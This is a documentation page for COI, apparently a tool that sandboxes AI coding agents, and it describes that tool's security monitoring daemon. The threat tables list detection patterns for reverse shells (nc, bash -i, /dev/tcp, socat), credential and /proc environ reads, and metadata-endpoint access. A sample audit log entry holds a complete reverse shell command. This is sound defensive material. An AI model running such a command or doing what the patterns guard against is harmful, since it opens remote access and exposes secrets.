# Security Monitoring

COI includes a built-in security monitoring system that actively watches AI tool behavior and responds to potential threats in real-time.

## Overview

The security monitoring daemon runs automatically during sessions and provides:

- **Real-time threat detection** for reverse shells, data exfiltration, and credential scanning
- **Automated response** based on threat severity (log → alert → pause → kill)
- **Persistent audit logging** in JSON Lines format
- **nftables-based network monitoring** for kernel-level packet visibility

## Enabling Security Monitoring

Security monitoring is enabled via the `--monitor` flag or configuration:

```bash
# Via CLI flag
coi shell --monitor

# Via config (~/.config/coi/config.toml)
[monitoring]
enabled = true
```

## Threat Detection

The monitoring system detects multiple threat categories:

### Process-Level Threats

| Threat | Detection Method | Response |
|--------|-----------------|----------|
| Reverse shells | Pattern matching on process commands (nc, bash -i, /dev/tcp) | Alert/Pause/Kill |
| Environment scanning | Detecting reads of /proc/*/environ, credential files | Alert |
| Data exfiltration | Large file read rates, bulk file access patterns | Alert/Pause |
| Suspicious processes | Known attack tool patterns (socat, ncat, etc.) | Alert |

### Network-Level Threats (nftables)

| Threat | Detection Method | Response |
|--------|-----------------|----------|
| Private network access | Connections to RFC1918 addresses (10.x, 172.16.x, 192.168.x) | Log/Alert |
| Metadata endpoint | Access to 169.254.169.254 (cloud metadata service) | Alert |
| Suspicious ports | Connections to common attack ports (4444, 5555, 31337) | Alert |
| DNS anomalies | Unusual DNS query patterns | Log |

## Automated Response

The system responds based on threat severity:

1. **Log**: Record the event for later review
2. **Alert**: Display warning to user in real-time
3. **Pause**: Suspend the container (user can resume or kill)
4. **Kill**: Terminate the container immediately

Configure response thresholds:

```toml
[monitoring]
enabled = true
auto_pause = true      # Pause on severe threats
auto_kill = false      # Don't auto-kill (default)
file_read_rate = 100   # Alert if >100 files read per second
```

## Audit Logs

All security events are logged to `~/.coi/audit/<container-name>.jsonl`:

```json
{"timestamp":"2026-02-18T10:23:45Z","container":"coi-abc123-1","type":"process","threat":"reverse_shell","command":"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1","severity":"critical","action":"pause"}
{"timestamp":"2026-02-18T10:24:01Z","container":"coi-abc123-1","type":"network","threat":"private_network","dest":"192.168.1.100:22","severity":"warning","action":"log"}
```

View audit logs:

```bash
# Real-time monitoring dashboard
coi monitor

# Review historical events
coi monitor audit

# Filter by container
coi monitor audit --container coi-abc123-1
```

## nftables Network Monitoring

For complete network visibility, COI uses nftables kernel-level packet filtering:

### Setup

```bash
# Install dependencies
sudo apt install nftables libsystemd-dev

# Add user to systemd-journal group
sudo usermod -aG systemd-journal $USER

# Allow passwordless nft commands
echo "$USER ALL=(ALL) NOPASSWD: /usr/sbin/nft" | sudo tee /etc/sudoers.d/coi-nft

# Verify setup
coi health --verbose
```

### How It Works

1. COI injects nftables rules that log packet metadata to systemd-journal
2. The monitoring daemon streams logs from journald in real-time
3. Suspicious patterns trigger alerts based on destination IPs and ports
4. All events are recorded to the audit log

### Configuration

```toml
[monitoring.nft]
enabled = true           # Enable nftables monitoring
rate_limit = 100         # Normal traffic: 100 packets/second logged
suspicious_unlimited = true  # No rate limit for suspicious traffic
```

## Health Checks

The `coi health` command verifies monitoring prerequisites:

```
MONITORING:
  [OK]   nftables           Available and configured
  [OK]   systemd journal    Access granted (systemd-journal group)
  [OK]   libsystemd         Development library installed
  [OK]   Monitoring config  Enabled with auto_pause=true
  [OK]   Audit log dir      ~/.coi/audit (writable)
  [OK]   Cgroup availability Cgroups v2 available
```

## Best Practices

1. **Always enable monitoring for untrusted projects** — Use `--monitor` when working with unfamiliar codebases

2. **Review audit logs after sessions** — Check `coi monitor audit` for any suspicious activity

3. **Configure appropriate thresholds** — Adjust `file_read_rate` based on your project's normal behavior

4. **Use network isolation together** — Combine monitoring with [Network Isolation](Network-Isolation) for defense-in-depth

5. **Don't disable auto_pause without good reason** — It's your last line of defense against active threats

## Limitations

- **Process monitoring requires cgroups v2** — Most modern Linux distributions use cgroupsv2 by default
- **nftables monitoring requires root (via sudo)** — Passwordless sudo is configured for specific nft commands only
- **macOS/Colima** — nftables monitoring is not available; process monitoring works via limactl wrapper

## Troubleshooting

### "nftables not available"

```bash
sudo apt install nftables
sudo systemctl enable --now nftables
```

### "systemd-journal access denied"

```bash
sudo usermod -aG systemd-journal $USER
# Log out and back in
```

### "Monitoring config disabled"

Add to `~/.config/coi/config.toml`:

```toml
[monitoring]
enabled = true
```

Or use the `--monitor` flag when starting sessions.
